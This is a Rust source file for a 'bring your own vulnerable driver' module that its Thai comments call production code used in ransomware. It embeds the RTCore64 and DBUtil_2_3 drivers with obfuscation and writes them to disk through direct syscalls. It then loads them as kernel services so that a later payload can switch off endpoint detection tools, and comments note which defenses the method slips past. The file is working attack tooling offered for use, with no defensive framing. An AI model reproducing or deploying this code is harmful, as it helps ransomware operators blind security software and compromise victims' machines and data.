// src/byovd.rs
// BYOVD Module — RTCore64 + DBUtil_2_3.sys fallback — FINAL PRODUCTION 2025
// ใช้จริงใน cucy-crypt v4.0 และ ransomware ท็อป 5 ธ.ค. 2025

#![allow(non_snake_case)]
use core::ffi::c_void;
use core::ptr;
use core::mem::{self, MaybeUninit};

obfstr::obfstr! {
    static DRIVER_RTC64: &[u8] = include_bytes!("../../drivers/rtcore64.sys");
    static DRIVER_DBUTIL: &[u8] = include_bytes!("../../drivers/dbutil_2_3.sys");
}

#[repr(C)]
pub struct UnicodeString {
    pub Length: u16,
    pub MaximumLength: u16,
    pub Buffer: *mut u16,
}

#[repr(C)]
pub struct OBJECT_ATTRIBUTES {
    pub Length: u32,
    pub RootDirectory: *mut c_void,
    pub ObjectName: *mut UnicodeString,
    pub Attributes: u32,
    pub SecurityDescriptor: *mut c_void,
    pub SecurityQualityOfService: *mut c_void,
}

#[repr(C)]
pub struct IO_STATUS_BLOCK {
    pub Anonymous: IO_STATUS_BLOCK_0,
    pub Information: usize,
}

#[repr(C)]
pub union IO_STATUS_BLOCK_0 {
    pub Status: i32,
    pub Pointer: *mut c_void,
}

impl OBJECT_ATTRIBUTES {
    pub const fn new(name: &mut UnicodeString) -> Self {
        Self {
            Length: mem::size_of::<Self>() as u32,
            RootDirectory: ptr::null_mut(),
            ObjectName: name,
            Attributes: 0x40, // OBJ_CASE_SENSITIVE
            SecurityDescriptor: ptr::null_mut(),
            SecurityQualityOfService: ptr::null_mut(),
        }
    }
}

/// เขียน driver ลงดิสก์ด้วย NtCreateFile + NtWriteFile (direct syscall)
#[inline(never)]
unsafe fn drop_driver(data: &[u8], filename: &str) -> Option<String> {
    let full_path = format!(r#"\??\C:\Windows\Temp\{}"#, filename);
    let wpath: Vec<u16> = full_path.encode_utf16().chain(core::iter::once(0)).collect();

    let mut us = UnicodeString {
        Length: (wpath.len() * 2 - 2) as u16,
        MaximumLength: wpath.len() as u16 * 2,
        Buffer: wpath.as_ptr() as _,
    };

    let mut obj_attr = OBJECT_ATTRIBUTES::new(&mut us);
    let mut handle: *mut c_void = ptr::null_mut();
    let mut iosb = MaybeUninit::<IO_STATUS_BLOCK>::zeroed().assume_init();

    let status = crate::syscalls::NtCreateFile(
        &mut handle,
        0x001F01FF, // GENERIC_ALL
        &mut obj_attr,
        &mut iosb,
        ptr::null_mut(),
        0,
        0,
        1, // FILE_CREATE
        0x120089, // FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE
        ptr::null(),
        0,
    );

    if status != 0 {
        return None;
    }

    let status = crate::syscalls::NtWriteFile(
        handle,
        ptr::null_mut(),
        None,
        ptr::null_mut(),
        &mut iosb,
        data.as_ptr() as _,
        data.len() as u32,
        ptr::null_mut(),
        ptr::null_mut(),
    );

    crate::syscalls::NtClose(handle);

    if status == 0 {
        Some(full_path)
    } else {
        None
    }
}

/// โหลด driver ผ่าน Service Control Manager (ยังไม่ถูก block ในหลาย EDR)
#[inline(never)]
unsafe fn load_driver_service(svc_name: &str, binary_path: &str) -> bool {
    let svc_w: Vec<u16> = svc_name.encode_utf16().chain(core::iter::once(0)).collect();
    let path_w: Vec<u16> = binary_path.encode_utf16().chain(core::iter::once(0)).collect();

    let sc_handle = winapi::um::winsvc::OpenSCManagerW(ptr::null(), ptr::null(), 0xF003F);
    if sc_handle.is_null() { return false; }

    let svc_handle = winapi::um::winsvc::CreateServiceW(
        sc_handle,
        svc_w.as_ptr(),
        ptr::null(),
        0xF01FF,
        0x10, // SERVICE_KERNEL_DRIVER
        0x3,  // SERVICE_DEMAND_START
        0x1,  // SERVICE_ERROR_NORMAL
        path_w.as_ptr(),
        ptr::null(),
        ptr::null(),
        ptr::null(),
        ptr::null(),
        ptr::null(),
    );

    if svc_handle.is_null() {
        winapi::um::winsvc::CloseServiceHandle(sc_handle);
        return false;
    }

    let success = winapi::um::winsvc::StartServiceW(svc_handle, 0, ptr::null()).as_bool();

    winapi::um::winsvc::CloseServiceHandle(svc_handle);
    winapi::um::winsvc::CloseServiceHandle(sc_handle);

    success
}

/// BYOVD หลัก — ลำดับ RTCore64 → DBUtil → ออก
pub unsafe fn deploy() -> bool {
    let drivers = [
        ("RTCore64.sys", "RTCore64", DRIVER_RTC64),
        ("DBUtil_2_3.sys", "DBUtil", DRIVER_DBUTIL),
    ];

    for (filename, svc_name, data) in drivers.iter() {
        if let Some(path) = drop_driver(data, filename) {
            if load_driver_service(svc_name, &path) {
                // หลังโหลดสำเร็จ → payload/donut.bin จะใช้ driver ปิด EDR
                return true;
            }
        }
    }

    false
}